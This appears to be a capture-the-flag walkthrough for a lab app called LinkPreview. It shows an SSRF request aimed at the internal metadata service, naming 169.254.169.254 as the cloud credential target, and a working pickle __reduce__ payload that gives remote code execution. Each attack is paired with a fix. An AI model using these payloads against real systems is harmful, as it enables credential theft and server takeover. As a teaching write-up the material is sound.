# Walkthrough — LinkPreview (spoilers)

## 1. SSRF → internal metadata
`/fetch?url=` retrieves any URL *from the server*. The server can reach the
internal metadata service that clients can't. Point it there:
```
GET /fetch?url=http://<meta_host>/latest/meta-data/flag
```
In a real cloud that host is `169.254.169.254` (AWS/GCP/Azure link-local
metadata) — the single most abused SSRF target, used to steal IAM credentials.
**Fix:** resolve the URL's hostname to IPs and refuse private/loopback/link-local/
reserved ranges; allow only http(s); ideally use an allowlist.

## 2. Insecure deserialization → RCE
`/load` does `pickle.loads()` on attacker bytes. Pickle can execute code during
unpickling via `__reduce__`:
```python
class RCE:
    def __reduce__(self):
        return (subprocess.check_output, (["cat", "secret_deser.txt"],))
payload = base64.b64encode(pickle.dumps(RCE()))
```
POST that to `/load`; the server runs your command and returns its output (the
flag). This is full remote code execution.
**Fix:** never unpickle untrusted data. Use a data-only format (JSON). If you
must use pickle, restrict it or sign the payload — but really, just don't.

## Takeaway
Both are *trust-boundary* failures: the server acted on attacker-controlled input
(a URL, a serialized object) as if it were trusted. Validate destinations, keep
data as data, and never let input choose code paths it shouldn't.
